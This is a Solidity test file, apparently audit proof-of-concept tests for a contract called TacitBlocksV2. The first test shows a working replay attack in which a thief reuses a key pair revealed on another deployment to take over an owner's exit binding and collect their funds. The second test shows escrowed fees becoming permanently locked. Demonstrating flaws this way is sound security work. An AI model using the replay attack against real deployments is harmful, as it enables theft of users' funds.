// SPDX-License-Identifier: MIT
pragma solidity 0.8.39;

import {TacitBlocksV2} from "../src/TacitBlocksV2.sol";
import {ExodusWorld} from "./TacitBlocksV2Exodus.t.sol";
import {TacitBlocksV2Test} from "./TacitBlocksV2.t.sol";

/// JW-1. A bind reveals (bindKey, nullifierKey). Nothing in the owner key ties it to one chain, and `commit` is open before the
/// freeze. Whoever saw the pair revealed on another deployment commits it here for their own address, long before a freeze, and
/// takes the owner's binding back from them when the freeze comes: the owner's commitment can never be the earlier one.
contract JW1_ExodusPreclaim is ExodusWorld {
    address payable bobOut = payable(address(0xB0));
    address thief = address(0x7E1EF);

    function test_JW1_aKeyPairSeenElsewhereTakesEveryExit() public {
        bytes32 bindKey = secretOf(1);
        bytes32 nk = nkFor(bindKey);

        // The attacker's only knowledge: (bindKey, nk), public since the owner's bind on another deployment. Chain id and address are public.
        chain.commit(keccak256(abi.encode(block.chainid, address(chain), bindKey, nk, thief)));

        // Much later this chain freezes. The owner does everything right, and first.
        _freeze();
        chain.commit(commitmentOf(bindKey, bobOut));
        vm.warp(now_() + 1 hours);
        chain.bind(bindKey, nk, bobOut);
        (address to,,) = chain.bindings(ownerOf(1));
        assertEq(to, bobOut, "the owner is bound");

        // One second before the owner's binding settles, the attacker reveals the older commitment.
        vm.warp(now_() + 1 days - 1);
        chain.bind(bindKey, nk, thief);
        (to,,) = chain.bindings(ownerOf(1));
        assertEq(to, thief, "the binding is the attacker's");

        // The owner cannot take it back: no commitment of theirs is older.
        vm.expectRevert(TacitBlocksV2.AlreadyBound.selector);
        chain.bind(bindKey, nk, bobOut);
        chain.commit(commitmentOf(bindKey, address(0xB0B)));
        vm.warp(now_() + 1 hours);
        vm.expectRevert(TacitBlocksV2.AlreadyBound.selector);
        chain.bind(bindKey, nk, address(0xB0B));

        // After the settle period anyone can exit the owner's note; it is credited to the attacker.
        vm.warp(now_() + 1 days);
        bytes32 asset = notes[1].asset;
        (, uint256 amount) = payoutOf(1);
        assertGt(amount, 0);
        chain.exit(ownerOf(1), one(exitOf(1)));
        assertEq(chain.owed(asset, thief), amount, "the note's worth is owed to the attacker");
        assertEq(chain.owed(asset, bobOut), 0, "and nothing to the owner");
    }
}

/// JW-2. A block may pass an overdue entry over unread once the chain is stuck. The fee its poster escrowed is then paid to nobody:
/// the block is paid only for entries it read, and a refund is only for entries no block has reached.
contract JW2_PassedOverEscrow is TacitBlocksV2Test {
    function test_JW2_theFeeOfAnEntryPassedOverIsNobodys() public {
        uint256 t = T0;
        vm.deal(bob, 1 ether);
        uint256 paid = chain.forceFeeNow() + 0.001 ether;
        vm.prank(bob);
        chain.force{value: paid}(abi.encodePacked(bytes32(0), ETH, uint8(0), hex"01"));
        uint256 fee = chain.forcedFee(0);
        assertEq(fee * chain.UNIT(), paid);
        assertEq(chain.forcedEscrow(), fee);

        uint256 edge = t + 10 minutes + 7 days;
        vm.warp(edge + 30 minutes);
        Blk memory b;
        b.time = edge;
        _check(alice, _skipping(b, 1, 1), b, bytes4(0));
        assertEq(chain.queueDone(), 1, "the entry was passed over");

        // The fee is still booked, owed to nobody, and not refundable.
        assertEq(chain.forcedEscrow(), fee, "still in the escrow book");
        assertEq(chain.owed(ETH, bob), 0);
        assertEq(chain.owed(ETH, alice), 0);
        assertEq(chain.totalOwed(ETH), 0);
        vm.expectRevert(TacitBlocksV2.NotFrozen.selector);
        chain.refundForced(0);

        // Nor after a freeze: write the `frozen` flag as a freeze would, and ask again.
        (bytes32 slot, uint256 off) = _frozenSlot();
        vm.store(address(chain), slot, bytes32(uint256(vm.load(address(chain), slot)) | (uint256(1) << (8 * off))));
        assertTrue(chain.frozen());
        vm.expectRevert(TacitBlocksV2.NotPending.selector);
        chain.refundForced(0);
        assertEq(chain.forcedEscrow(), fee, "locked for good");
    }

    function _frozenSlot() internal pure returns (bytes32, uint256) {
        return (bytes32(uint256(FROZEN_SLOT)), FROZEN_OFFSET);
    }

    uint256 constant FROZEN_SLOT = 15; // filled from `forge inspect TacitBlocksV2 storageLayout`
    uint256 constant FROZEN_OFFSET = 30;
}
